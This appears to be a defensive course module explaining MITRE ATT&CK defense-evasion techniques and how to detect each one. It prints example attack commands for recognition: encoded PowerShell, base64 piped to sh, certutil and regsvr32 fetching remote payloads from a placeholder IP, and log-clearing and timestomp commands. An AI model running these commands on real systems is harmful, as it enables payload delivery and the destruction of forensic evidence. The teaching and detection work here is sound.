# Defense Evasion

Course: SEC-100 (Cybersecurity Essentials) · Module 21 · Level 100 (OSCC-SEC)
Previous: Attacking Endpoints · Next: Offensive Cloud Fundamentals

Module 20 walked the host attack flow up to **persistence**. But a real intrusion is noisy: every
command run, file written and connection made leaves a trace that antivirus, endpoint detection and
response (EDR), and a watching SOC can catch. **Defense evasion** is the attacker's answer to that — the
set of techniques used to *avoid, blind, or tamper with* the defences and the evidence they produce. In
MITRE ATT&CK it is a whole tactic of its own, **Defense Evasion (TA0005)**.

This is a **level-100, detection-first** module. We explain each evasion technique *conceptually* — just
enough to recognise it — and then spend most of our energy on the thing a beginner SOC analyst, IT
generalist or junior incident responder actually gets paid for: **the artifacts each technique leaves
behind, and how to spot them.** Evasion is never perfect. Blinding one sensor usually trips another, and
the act of tampering is itself a loud signal. We are learning to hear it.

> **Scope and intent.** This module does **not** teach you to build evasive malware, defeat a specific
> antivirus, or weaponise anything. That craft lives in PEN-200 and especially **PEN-300 (OSEP)**, and it
> belongs only in authorised engagements. Everything here is framed for the defender. The lab you run
> contains **benign, simulated telemetry** — no malware, nothing that touches a real security tool — and
> your job throughout is to *detect*, not to evade.

## Learning objectives

By the end of this module you should be able to:

1. Define **defense evasion** and place it within the MITRE ATT&CK framework (tactic TA0005), naming its
   common sub-techniques.
2. Explain, at a conceptual level, how attackers use **obfuscation/encoding**, **living-off-the-land
   binaries (LOLBins/LOLBAS)**, **impairing defences and clearing logs**, **timestomping**, **process
   injection and masquerading**, and **encrypted / fronted C2 traffic** to avoid detection.
3. For each technique, state the **telemetry artifact** it leaves — EDR events, PowerShell script-block
   logs, Sysmon events, process-ancestry anomalies, Windows Event ID **1102**, and file-integrity /
   timestamp anomalies.
4. Write a simple **detection** (grep / jq / a short Python script) that recovers or flags a given
   evasion artifact from a log sample.
5. Describe a **defence-in-depth** posture that makes evasion hard and loud: tamper-resistant centralised
   logging, EDR, command-line and script-block logging, Sysmon, behavioural detection, file-integrity
   monitoring, and alerting on log-clear events.

## Background

### What "defense evasion" means

Picture the defences on a modern endpoint and network as a set of **sensors and barriers**:

- **Antivirus (AV)** scans files and memory for known-bad patterns (signatures) and suspicious
  behaviour (heuristics).
- **EDR** records a continuous stream of *behaviour* — process starts, file writes, registry changes,
  network connections — and raises alerts on suspicious patterns, keeping a timeline an analyst can
  replay.
- **Logs** (operating-system event logs, application logs, firewall and proxy logs) are the written
  record of what happened.
- **A SOC** (Module 24) collects those logs centrally in a SIEM and hunts through them.

Defense evasion is everything an attacker does to get past this machinery while still achieving their
goal. It breaks down into three broad ambitions:

1. **Don't be recognised.** Change the *form* of a payload or command so a signature or a human skim
   does not flag it (obfuscation, encoding, encryption).
2. **Don't look malicious.** Achieve the goal using *trusted* tools and *normal-looking* processes, so
   there is nothing obviously foreign to alert on (living-off-the-land, masquerading, process injection).
3. **Don't leave evidence — or blind the sensor.** Delete or alter the record after the fact, or disable
   the thing that records (clearing logs, timestomping, impairing defences).

```
  DEFENCES                         EVASION AMBITION              EXAMPLE TECHNIQUES
  ----------------------------     ------------------------      -----------------------------
  AV signatures / file scan   ->   don't be recognised      ->  obfuscation, encoding, packing
  EDR behaviour timeline      ->   don't look malicious     ->  LOLBins, masquerading, injection
  Event logs / SIEM           ->   don't leave evidence     ->  clear logs, timestomp, kill agent
  Network / proxy inspection  ->   don't look like C2       ->  encryption, domain fronting
```

### The defender's key insight: evasion is itself a signal

The most important idea in this whole module: **the attempt to evade is detectable.** A payload that is
base64-encoded is *more* suspicious than a plain one, because legitimate admins rarely hide their
commands. A security log that was cleared leaves an event *saying it was cleared*. A file whose modified
time is years older than its creation time is screaming "someone changed my timestamp". Antivirus being
disabled generates an event. Defenders don't only look for malicious *content*; they look for the
*anomalies and tampering that evasion produces*. You are learning to treat evasion as evidence.

### Where this maps in ATT&CK

MITRE ATT&CK's **Defense Evasion (TA0005)** tactic is one of the largest, with dozens of techniques. The
handful this module covers, with their IDs (so you can look up the detection guidance on attack.mitre.org):

| Technique (this module)                 | ATT&CK ID(s)                              |
|-----------------------------------------|-------------------------------------------|
| Obfuscated / encoded files & commands   | T1027, T1140 (Deobfuscate/Decode)         |
| Living-off-the-land: signed binaries    | T1218 (System Binary Proxy Execution)     |
| Ingress tool transfer via LOLBins       | T1105                                     |
| Impair defences (disable AV/logging)    | T1562 (.001 Disable or Modify Tools)      |
| Clear / tamper with logs                | T1070 (.001 Clear Windows Event Logs)     |
| Timestomp                               | T1070.006                                 |
| Process injection                       | T1055                                     |
| Masquerading                            | T1036 (.005 match legitimate name/path)   |
| Encrypted C2 channel                    | T1573                                     |
| Proxy / domain fronting                 | T1090 (.004 Domain Fronting)              |

## Technique walkthroughs

> Every walkthrough below follows the same shape: **what** the technique is, **why** it helps the
> attacker, and — the part that matters — **what it leaves for you to detect.** Commands appear so you can
> recognise them in a log, not so you can run them against anyone.

### 1. Obfuscation and encoding (T1027 / T1140)

**What.** Transforming a payload or command so it no longer matches a signature and is not readable at a
glance. The simplest and most common form is **encoding** — reversibly rewriting data, e.g. **Base64** —
which is *not* encryption (no key, trivially reversible) but defeats a naive string match and hides
intent from a human skim. Attackers also use string concatenation, variable substitution, and packers
that compress/encrypt the real payload until runtime.

**Why it works.** A signature looking for the literal text `Invoke-Mimikatz` will not match
`SW52b2tlLU1pbWlrYXR6` (its Base64). PowerShell even has a built-in `-EncodedCommand` (`-enc`) flag that
takes Base64 of UTF-16LE text — designed for legitimate quoting, routinely abused to hide intent.

**Recognise it:**

```
# A downloaded script piped through base64 on Linux:
echo SW52b2tlL...<long blob>... | base64 -d | sh

# PowerShell running a hidden, encoded command on Windows:
powershell -nop -w hidden -enc VwByAGkAdABlAC0ATwB1AHQAcAB1AHQA...
```

**What it leaves to detect:**

- **Long Base64 blobs on a command line.** Legitimate commands are rarely long strings of
  `A-Za-z0-9+/=`. High-entropy or long-token command lines are a classic hunt.
- **The `-enc` / `-EncodedCommand` flag**, `-w hidden`, `-nop` (NoProfile), `FromBase64String`, `IEX`
  (`Invoke-Expression`) — all high-signal strings in a PowerShell command line.
- **PowerShell Script-Block Logging (Event ID 4104).** This is the defender's superpower here: Windows
  can log the **deobfuscated** script block *as PowerShell actually executed it*, after decoding. The
  attacker hid the command; the log shows it in clear. (Enable it via Group Policy.)
- The mere act of **decoding** — you, the analyst, reverse the Base64 and read the real intent. Encoding
  only delays an analyst; it does not stop one. (You do exactly this in the lab.)

### 2. Living off the land — LOLBins / LOLBAS (T1218, T1105)

**What.** Instead of bringing an obvious malicious `.exe` (which AV would scan), the attacker uses
**tools already present and trusted** on the system to do the dirty work. On Windows these are
**LOLBins** (Living-Off-the-Land Binaries) catalogued by the **LOLBAS** project; on Linux the equivalent
is **GTFOBins**. Classic examples: `certutil.exe` (a certificate tool that can also download files),
`mshta.exe`, `regsvr32.exe`, `rundll32.exe`, `bitsadmin.exe`; on Linux `curl`, `wget`, `python`, `bash`.

**Why it works.** These binaries are **signed by Microsoft** (or shipped by the distro), already
installed, and legitimately used by admins — so AV won't flag the binary itself, and allowlisting that
only checks "is this a trusted program?" waves them through. The maliciousness is in *how* they are used.

**Recognise it:**

```
# certutil used NOT for certificates but to download a file (ingress tool transfer):
certutil.exe -urlcache -split -f http://192.0.2.10/u.txt payload.bin

# regsvr32 fetching and running a remote script (the "Squiblydoo" pattern):
regsvr32 /s /u /i:http://192.0.2.10/file.sct scrobj.dll
```

**What it leaves to detect:**

- **Odd arguments / odd context.** `certutil` with `-urlcache -f <http URL>` is downloading, not doing
  certificate work. The *combination of binary + arguments* is the signal, so **command-line logging is
  essential** — the process name alone (`certutil.exe`) looks innocent.
- **Unusual parentage.** `certutil.exe` whose parent is `powershell.exe` whose parent is `winword.exe`
  is a document spawning a download tool — a textbook malicious chain. **Process ancestry** (Sysmon Event
  ID 1 records `ParentImage`) is how you catch it.
- **Network connections from binaries that shouldn't make them.** Sysmon Event ID 3 (network connect)
  from `certutil.exe` or `mshta.exe` reaching an external IP is anomalous.
- Curated detection lists exist: the LOLBAS and GTFOBins sites document each binary's abusable arguments,
  which map directly to detection rules.

### 3. Impairing defences and clearing logs (T1562, T1070)

**What.** Rather than sneak past the sensor, **turn it off or erase what it recorded.** This includes
stopping or uninstalling the AV/EDR agent, disabling logging (e.g. PowerShell transcription, the Windows
audit policy, Linux `auditd`), and **clearing event logs** after the fact.

**Why it works.** If the agent isn't running, it can't alert. If the log is wiped, the forensic timeline
has a hole. On Windows the audit (Security) log can be cleared with `wevtutil cl` or
`Clear-EventLog`; on Linux an attacker might truncate `/var/log/auth.log` (`: > /var/log/auth.log`) or
run `history -c` to wipe shell history.

**Why it fails — and how you detect it:**

- **Clearing the Windows event log writes Event ID 1102** ("The audit log was cleared") into the very log
  that was just cleared — recording *who* cleared it and *when*. This is one of the highest-fidelity
  alerts in all of security monitoring: a 1102 outside a known maintenance window is an incident until
  proven otherwise. (The System log similarly records 104 for other logs being cleared.)
- **Stopping the EDR/AV service** generates service-stopped and tamper-protection events; modern EDR has
  **tamper protection** that resists being killed and alerts when someone tries.
- **Gaps in centralised logs.** This is the killer counter: if logs are **shipped off the host in real
  time** to a SIEM (Module 24), clearing the *local* copy achieves nothing — the central copy already has
  the record. A sudden silence from a host that normally chats is itself an alert ("log source went
  quiet").
- **Shell history wiped / `auditd` stopped** shows up as a `history -c` in the kernel/audit execve
  record, or an audit-daemon-stopped event. Kernel-level process auditing sees the command even if the
  user's `~/.bash_history` is later emptied.

### 4. Timestomp (T1070.006)

**What.** Altering a file's timestamps — modified/accessed/created (MACB) times — so a malicious file
blends in with old, legitimate system files and slips past a "what changed recently?" triage. On Linux,
`touch -t 202001010000 evil.sh` backdates the modify time; on Windows, tooling can set all four NTFS
timestamps.

**Why it works.** Incident responders often sort a directory by modified time to find "what's new."
A backdated file sinks to the bottom of that list, next to files from years ago.

**What it leaves to detect:**

- **Timestamp inconsistencies.** `touch` and most user-space tools can change the **modify (mtime)** and
  **access (atime)** times, but **not** the **inode change time (`ctime`)** on Linux — the kernel updates
  `ctime` whenever metadata changes, and it cannot be set with `touch`. So a file whose **mtime is years
  older than its ctime** is a timestomp tell. On Windows NTFS, the `$STANDARD_INFORMATION` timestamps can
  be forged but the `$FILE_NAME` attribute in the MFT is harder to alter — a mismatch between them is the
  classic forensic giveaway.
- **Impossible or improbable times.** A system binary dated before the OS was installed, sub-second
  timestamps that are suspiciously round (`.0000000`), or a file older than its parent directory.
- **File-Integrity Monitoring (FIM).** A FIM baseline records each watched file's hash and metadata; any
  change — including a timestamp that no update explains — raises an alert. FIM doesn't care what the
  timestamp *says*; it noticed the file changed at all.

### 5. Process injection and masquerading (T1055, T1036)

**What.** Two ways to make malicious activity wear a trusted disguise.
**Process injection** places attacker code *inside* another, legitimate running process (e.g. injecting
into `explorer.exe`), so the malicious threads run under a trusted process's identity. **Masquerading**
makes a malicious file or process *look* legitimate by copying a trusted name or location — e.g. naming
malware `svchost.exe` but running it from `C:\Users\Public\` instead of `C:\Windows\System32\`.

**Why it works.** An analyst skimming a process list sees `svchost.exe` and moves on — it's one of dozens
of legitimate `svchost` instances. Injected code has no process of its own to flag.

**What it leaves to detect:**

- **Wrong path / wrong parent for a known name.** The real `svchost.exe` lives in `System32` and is
  started by `services.exe`. A `svchost.exe` in a user directory, or parented by `explorer.exe`, is
  masquerading. Likewise `lsass.exe`, `csrss.exe` have exactly one correct home. **Known-good path and
  parent baselines** catch this instantly.
- **Spelling and look-alikes.** `scvhost.exe`, `svch0st.exe`, trailing spaces, or Unicode look-alikes.
- **Signature mismatch.** The real system binaries are Microsoft-signed; a masquerading copy usually
  isn't, or is self-signed.
- **Injection telemetry.** EDR and Sysmon flag the API calls injection relies on — `CreateRemoteThread`
  (Sysmon Event ID 8), suspicious `OpenProcess`/`WriteProcessMemory`, and access to `lsass` memory
  (Sysmon Event ID 10). A process with an executable memory region not backed by a file on disk
  (unbacked/floating code) is a strong injection indicator EDR looks for.

### 6. C2 and network-traffic evasion (T1573, T1090)

**What.** Once an attacker has a foothold, the compromised host usually talks to a **command-and-control
(C2)** server for instructions. To evade network inspection they **encrypt** that channel (T1573, e.g.
tunnel over HTTPS/TLS so a proxy sees only ciphertext) and may **blend in** with legitimate destinations
— including **domain fronting (T1090.004)**, where the traffic appears (in the visible TLS SNI / HTTP
Host) to go to a popular, trusted domain on a large CDN, while actually being routed to the attacker's
server behind that CDN.

**Why it works.** Encryption hides the *content* of C2 from signature-based network inspection. Domain
fronting hides the *destination*, so blocking "the bad domain" doesn't help because the visible domain is
a trusted one shared by thousands of legitimate sites. (Note: the big CDNs have largely clamped down on
classic domain fronting, but the *concept* — hiding behind trusted infrastructure — endures.)

**What it leaves to detect (behaviour over content):**

- **Beaconing patterns.** C2 often "phones home" on a regular interval. Regular, periodic connections of
  similar size to one destination — even over HTTPS where you can't read the payload — are a hallmark.
  You detect the *rhythm*, not the content.
- **TLS/JA3 and certificate anomalies.** Self-signed or odd certificates, rare TLS fingerprints, or a
  mismatch between the SNI and the actual IP/hosting (a sign of fronting).
- **Unusual destinations and volumes.** A workstation that suddenly uploads a lot of data, or connects to
  a host no one else in the org talks to (rare-destination analysis), or DNS with long/odd subdomains
  (DNS tunnelling).
- **Proxy and DNS logs** are the key data sources — even when traffic is encrypted, the *metadata*
  (who talked to whom, how often, how much, with what certificate) is enough to hunt on.

## Tools reference

Analyst-side only — you use these to *detect*, and that is all the lab needs. Nothing here is offensive
tooling.

| Tool / command            | What it does (for the defender)                          | One-line example |
|---------------------------|----------------------------------------------------------|------------------|
| `base64 -d`               | Decode a Base64 blob you found in a log to read intent   | `echo <blob> \| base64 -d` |
| `grep -E` / `rg`          | Hunt for suspicious strings/patterns across log files    | `grep -E 'base64 -d\|-enc' *.log` |
| `jq`                      | Query/filter JSON-lines logs (Sysmon-style events)       | `jq 'select(.EventID==1)' sysmon.jsonl` |
| Python 3 (stdlib)         | Decode, parse CSV/JSON, score anomalies in a short script| `python3 -c "import base64; ..."` |
| Sysmon (reference)        | Rich Windows process/network/file telemetry (Event IDs)  | ID 1 process, 3 network, 8 remote-thread, 11 file |
| PowerShell Script-Block Logging | Logs deobfuscated script blocks (Event ID 4104)    | enable via GPO; hunt 4104 |
| Windows Event ID 1102     | "The audit log was cleared" — high-fidelity tamper alert | SIEM alert on any 1102 |
| `stat` / MFT timestamps   | Compare mtime vs ctime (and `$SI` vs `$FN`) for timestomp| `stat file` |
| FIM (AIDE/Tripwire/Wazuh) | Baseline file hashes+metadata, alert on any change       | `aide --check` |
| Sigma rules (reference)   | Vendor-neutral detection rules you can convert to a SIEM | <https://sigmahq.io> |

## Common pitfalls

- **Thinking encoding is encryption.** Base64 has no key; it only *delays* an analyst. If a blob is
  Base64, decode it — the intent is right there.
- **Alerting on the binary name alone.** `certutil.exe` and `powershell.exe` are everywhere and almost
  always benign. The signal is **binary + arguments + parent**; without command-line and ancestry
  logging you will drown in false positives or miss the attack entirely.
- **Trusting a single sensor.** AV off? EDR should still see it. Logs cleared locally? The SIEM copy
  survives. Evasion exploits gaps *between* sensors; defence in depth closes them.
- **Sorting only by modified time during triage.** That is exactly the sort timestomping defeats. Compare
  mtime against ctime / `$FN`, and lean on FIM, which doesn't trust the timestamp at all.
- **Treating a cleared log as "nothing to see."** A gap or a 1102 is not the absence of evidence — it *is*
  the evidence. Investigate the silence.
- **Reading encrypted C2 as undetectable.** You can't read the payload, but the *metadata* (timing,
  volume, destination, certificate) is plenty to hunt on. Detect behaviour, not content.
- **Confusing awareness with capability.** Recognising these techniques (this module) is not the same as
  performing them safely and legally on an engagement (PEN-300). Stay on the detection side.

## Detection and mitigation

Defence against evasion is **defence in depth**: assume any one control can be blinded, and arrange them
so that blinding one trips another and the tampering itself raises an alarm. Concretely:

**Tamper-resistant, centralised logging (the foundation).**
Ship logs off every host **in real time** to a central SIEM the endpoint's user cannot reach (Module 24).
Once the authoritative copy lives elsewhere, clearing the local log (T1070) destroys nothing and the
clear event is still captured. Protect the pipeline itself: restrict who can stop the log/forwarding
service, and **alert when a log source goes quiet** — unexpected silence from a chatty host is an
incident signal.

**Alert on log-clear and defence-tampering events, loudly.**
Treat **Windows Event ID 1102** (Security log cleared) and **104** (other logs cleared), plus AV/EDR
service-stop and tamper-protection events, as **high-severity** alerts that page a human. These are
rarely legitimate outside a known maintenance window and are among the highest-fidelity signals you have.
Enable EDR **tamper protection** so the agent resists being killed and reports attempts.

**Command-line and script-block logging (de-obfuscation for free).**
Enable **process command-line auditing** (Windows Event ID 4688 with command line, or Sysmon Event ID 1)
and **PowerShell Script-Block Logging (4104)** and module/transcription logging. These turn obfuscation
inside out: 4104 records the script as PowerShell actually ran it — *decoded* — so the `-enc` blob and
the `IEX (New-Object Net.WebClient)...` show up in clear. On Linux, enable **`auditd`/execve auditing**
and ship it, so the real command survives a later `history -c`.

**EDR and behavioural detection (catch the "don't look malicious" tricks).**
Signature AV alone loses to obfuscation and LOLBins; **EDR** adds the behavioural layer that catches them:
anomalous process ancestry (Office → PowerShell → certutil), signed binaries used with download
arguments, remote-thread creation and `lsass` access (injection), and unbacked executable memory. Feed it
curated detection content (Sigma rules, LOLBAS/GTFOBins-derived rules) and tune to your environment.

**Sysmon and a known-good baseline (catch masquerading).**
Deploy **Sysmon** for rich process/network/file/registry telemetry, and baseline the **correct path and
parent** of sensitive system processes (`svchost`, `lsass`, `services`, `csrss`). Alert when a protected
name runs from the wrong directory, has the wrong parent, is unsigned, or is misspelled — that is
masquerading (T1036) caught at the door.

**File-Integrity Monitoring (catch timestomp and tampering).**
Run **FIM** (AIDE, Tripwire, Wazuh, OSSEC) over system directories and critical files: baseline each
file's hash and metadata and alert on *any* change. FIM defeats timestomping because it does not trust
the timestamp — it notices the file changed at all. In triage, compare **mtime vs ctime** (Linux) and
**`$STANDARD_INFORMATION` vs `$FILE_NAME`** (NTFS) to spot forged times directly.

**Application control / allowlisting with argument awareness.**
Restrict which executables and scripts may run (AppLocker, WDAC, `fapolicyd` on Linux). Crucially, pair it with
**LOLBin-aware rules** — allowlisting that only asks "is this binary trusted?" waves `certutil` and
`regsvr32` straight through; add rules for their abusable argument patterns, and block or constrain
scripting hosts (`mshta`, `wscript`, macros from the internet) where the business doesn't need them.

**Network monitoring on metadata (catch encrypted/fronted C2).**
You cannot read encrypted C2, so hunt the **metadata**: proxy and DNS logs, **beacon/periodicity**
detection, rare-destination and data-volume analysis, TLS/JA3 fingerprinting, and SNI-vs-destination
mismatches that reveal fronting. Egress-filter so only approved destinations/ports are reachable, inspect
TLS at the proxy where policy and law allow, and alert on DNS with long or high-entropy subdomains
(tunnelling).

**Reduce the attack surface and keep humans in the loop.**
Patch (less to exploit), least privilege (Module 20 — tampering with defences usually needs admin, so
don't hand it out), and disable unneeded interpreters/features. Above all, **assume evasion will be
attempted** and design monitoring so the *attempt* is the alert.

## Key takeaways

- **Defense evasion (MITRE ATT&CK TA0005)** is everything attackers do to avoid, blind, or tamper with
  defences and the evidence they produce — a core phase of nearly every intrusion.
- The three ambitions: **don't be recognised** (obfuscation/encoding), **don't look malicious** (LOLBins,
  masquerading, injection), **don't leave evidence / blind the sensor** (clear logs, timestomp, kill the
  agent), plus **don't look like C2** (encryption, fronting).
- **Evasion is itself a signal.** Encoded commands, cleared logs (Event ID **1102**), backdated files,
  disabled agents, and odd traffic rhythms are anomalies you hunt *for* — the attempt to hide is evidence.
- **Encoding ≠ encryption**: Base64 only delays an analyst. Decode it and read the intent. Script-block
  logging (4104) even logs the decoded command for you.
- **LOLBins** use trusted, signed binaries; detect them by **argument + parent-process context**, not by
  name — which is why **command-line and process-ancestry logging** are non-negotiable.
- **Masquerading** is beaten by **known-good path/parent/signature baselines**; **timestomp** is beaten by
  **mtime-vs-ctime comparison and FIM**; **log-clearing** is beaten by **tamper-resistant centralised
  logging** that already holds the record.
- The defensive core is **defence in depth**: centralised tamper-resistant logs + EDR + command-line and
  script-block logging + Sysmon baselines + FIM + metadata-based network detection, with **loud alerts on
  any log-clear or defence-tampering event.**
- The deep offensive craft is **out of scope** here and lives in PEN-300 (OSEP), for authorised use only.

## Further reading

- MITRE ATT&CK — Defense Evasion tactic (TA0005) and its techniques: T1027, T1140, T1218, T1105, T1562,
  T1070 (.001/.006), T1055, T1036, T1573, T1090 — <https://attack.mitre.org/tactics/TA0005/>
- LOLBAS project (Windows living-off-the-land binaries) — <https://lolbas-project.github.io/>
- GTFOBins (Unix equivalents) — <https://gtfobins.github.io/>
- Microsoft — PowerShell Script-Block Logging and transcription; "Use Windows Event Forwarding to help
  with intrusion detection" — <https://learn.microsoft.com/>
- Microsoft Sysinternals — Sysmon and its event schema — <https://learn.microsoft.com/sysinternals/downloads/sysmon>
- Windows security auditing: Event ID 1102 (audit log cleared) and 4688 (process creation with command
  line) — <https://learn.microsoft.com/windows/security/threat-protection/auditing/>
- SigmaHQ — vendor-neutral detection rules — <https://sigmahq.io/>
- NIST SP 800-92, *Guide to Computer Security Log Management* — <https://csrc.nist.gov/>
- OffSec PEN-300 (OSEP) course page, for the advanced evasion this module only introduces —
  <https://www.offsec.com/courses/pen-300/>
